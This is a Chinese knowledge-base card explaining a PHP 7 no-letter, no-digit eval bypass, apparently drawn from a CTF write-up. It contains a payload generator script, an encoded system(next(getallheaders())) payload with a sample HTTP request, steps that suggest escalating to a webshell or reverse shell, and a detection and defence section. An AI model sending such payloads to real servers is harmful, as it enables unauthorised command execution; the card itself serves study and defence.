---
id: web-php-rce-no-alnum-array-literal-false-index-call
title: 无字母数字 RCE 函数调用构造：取反字节数组元素加 false 下标取回函数名后调用（PHP 7 未定义常量当字符串）
type: scenario
domain: web
path: web/php/rce
technique: php-no-alnum-bitwise-not-array-literal-call
tags:
- php
- rce
- no-alnum
- bitwise-not
- array-literal
- function-call
- ctf
- php7
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V928
  verified_at: '2026-11-17T21:32:44+08:00'
  notes: 已对照原文与图05/06核对。修正：PoC 编码样例 getallheaders 漏写一个 %93（13 字节应为 %98%9A%8B%9E%93%93%97%9A%9E%9B%9A%8D%8C，原样例解码为 getalheaders 会调用未定义函数），已按图06 原文实际成功 payload 补全；修正后 system/next/getallheaders 三段补码与原文字符串及生成脚本逐字节一致（已用脚本解码验证）。原理（PHP7 未定义常量当字符串、~逐字节取反、[~X] 单元素数组、[!0xFF] 中 !常量=false 作下标取回函数名再可变函数调用、PHP8 失效）与原文一致；原文通过该 payload + code 整数原像爆破打出 flag（图06）。与既有中文取反/异或/或/自增卡为不同构造，仅 related；与 header 通道无参链卡不同层。原文无版本区间，无 CVE。未验证点：未在本库复跑
url: /docs/web/php/rce/web-php-rce-no-alnum-array-literal-false-index-call/
draft: false
kb_aliases:
- 无字母数字 RCE 取反数组调用
- 取反字节加数组下标构造
- 0xFF 未定义常量做下标
- PHP7 未定义常量取反
- 取反 payload 生成脚本
---

## 一句话结论

在过滤全部字母与数字、只留符号和 `~` 的 eval 场景中，可用 `[~<函数名补码字节>][!<0xFF 单字节>](参数)` 的形态构造任意函数调用：PHP 7 把未定义常量名当作字符串，`~` 逐字节取反即还原函数名，`[~X]` 是单元素数组；`[!<0xFF>]` 中 `!` 作用于由单字节 0xFF 组成的未定义常量名，PHP 7 将其视为非空字符串（真），取反得 `false`，数组访问把 `false` 转为整数键 0，从而取回函数名字符串，再以 `(...)` 作为可变函数调用；把嵌套表达式逐层拼起来即可执行 `system(next(getallheaders()))` 一类无参链。

## 原理

- 取反构造：对目标函数名每个字符 `c`，取 `255-ord(c)` 得到补码字节（如 `s`=0x73 → 0x8C），把这些高位字节直接写进 payload（URL 编码为 `%8C` 等）。PHP 标识符允许 0x80-0xFF 字节，因此 `~<字节串>` 被解析为“对未定义常量取反”。
- PHP 7 行为：未定义常量被当作其名字符串（只发 Warning/Deprecation，`error_reporting(0)` 下无输出），`~` 作用于字符串时逐字节按位取反，得到目标函数名字符串。
- 函数调用构造：`[~X]` 是只含该字符串的数组字面量；`[!<0xFF>]` 的键表达式是 `!` 加一个由单字节 0xFF 构成的未定义常量——PHP 7 把它当非空字符串（真），取反为 `false`，数组访问把 `false` 转为整数键 0，于是取回 `~X` 得到的函数名字符串；紧随其后的 `(...)` 让 PHP 以字符串变量函数的方式调用它。
- 嵌套：每个内层调用的结果作为外层参数，形成 `system(next(getallheaders()))` 等无参链；整串只含 `[ ] ~ ! ( ) ;`、百分号编码的高位字节与 URL 编码字符，不含字母数字。
- 版本边界：PHP 8 起未定义常量直接抛 `Error`，该构造失效；PHP 7.4 会发 Deprecated 提示但通常仍可用（取决于错误显示与自定义错误处理）。

## 触发条件

- 存在 `eval($input)` 动态执行入口，且过滤禁止 `[A-Za-z0-9]`（可能同时禁引号、空格等），但允许 `[`、`]`、`~`、`!`、`(`、`)`、`;` 与高位字节。
- 目标 PHP 为 7.x（未定义常量按字符串处理），且错误输出不会中断执行。
- 需要调用的函数未被 `disable_functions` 禁用，URL 解码后高位字节能原样进入 PHP 源码。

## 利用步骤

1. 确认过滤：提交含字母的 payload 被拒，而 `[~%8C%86%8C%8B%9A%92][!%FF]()` 形态可通过校验（该形态对应 `system()`，注意无参数会因缺少参数报错，可换成 `phpinfo` 等零参函数验证）。
2. 用生成脚本把目标调用链编码：对每个函数名的每个字符取 `"%"+hex(255-ord(c))`，包成 `[~<补码>][!%FF](`，按嵌套顺序拼接并在末尾补 `)` 与 `;`。
3. 发送编码后的 payload（URL 编码或直接放 POST body），使 PHP 解码出高位字节后解析。
4. 验证：嵌套 `system(next(getallheaders()))`，把命令放在 User-Agent 头，响应回显命令结果即成功。
5. 换成读文件、写 webshell 或反弹 shell 的调用链。

## PoC

生成脚本（原文）：

```python
def one(s):
    ss = ""
    for each in s:
        ss += "%" + str(hex(255 - ord(each)))[2:].upper()
    return f"[~{ss}][!%FF]("

while 1:
    a = input(":>").strip(")")
    aa = a.split("(")
    s = ""
    for each in aa[:-1]:
        s += one(each)
    s += ")" * (len(aa) - 1) + ";"
    print(s)
```

编码结果（节选）：

```text
# system(next(getallheaders())) 编码后形态
[~%8C%86%8C%8B%9A%92][!%FF]([~%91%9A%87%8B][!%FF]([~%98%9A%8B%9E%93%93%97%9A%9E%9B%9A%8D%8C][!%FF]()));
```

```http
POST /index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

cmd=<上面的编码串>&code=<验证码>
```

命令执行结果取决于 `next(getallheaders())` 取到的请求头值（原文把命令放在 User-Agent）。

## 变体与关联

- 同类无字母数字构造：异或法、按位或法、自增法、中文多字节取反法，见 [[web-php-rce-no-alnum-xor-encoded-string-construction]]、[[web-php-rce-no-alnum-bitwise-or-string-construction]]、[[web-php-rce-no-alnum-self-increment-variable-function]]、[[web-php-rce-no-alnum-bitwise-not-chinese-char]]。
- 本卡区别于中文取反卡：不使用字符串变量偏移，而是利用“未定义常量名即字符串 + 单元素数组 + false 下标”，PoC 形态完全不同，且依赖 PHP 7 常量语义。
- 数据入口与无参链：`getallheaders`/`next` 见 [[web-php-rce-no-param-header-channel-end-array-shift]]；`get_defined_vars` 见 [[web-php-rce-no-param-get-defined-vars]]。
- 边界：PHP 8 失效；若 `[`/`]`/`!`/`~` 被过滤则需换构造；高位字节若被 WAF 规范化/拦截则失效。

## 检测与防御

- 检测：eval 参数中出现 `[~` + 大量高位字节（0x80-0xFF）+ `][!` 的组合；与字母数字黑名单不符的二进制/百分号编码请求体；请求头中携带 PHP/命令代码。
- 防御：不要依赖字母数字黑名单，禁止 eval/assert；对输入做 UTF-8 合法性、字符集白名单与 AST 分析；WAF 规则覆盖 `[~`、`[!` 与高位字节序列。
- 加固：升级 PHP 8+ 并消除动态执行；`disable_functions` 覆盖 `getallheaders`、`system` 等；关闭详细错误显示。
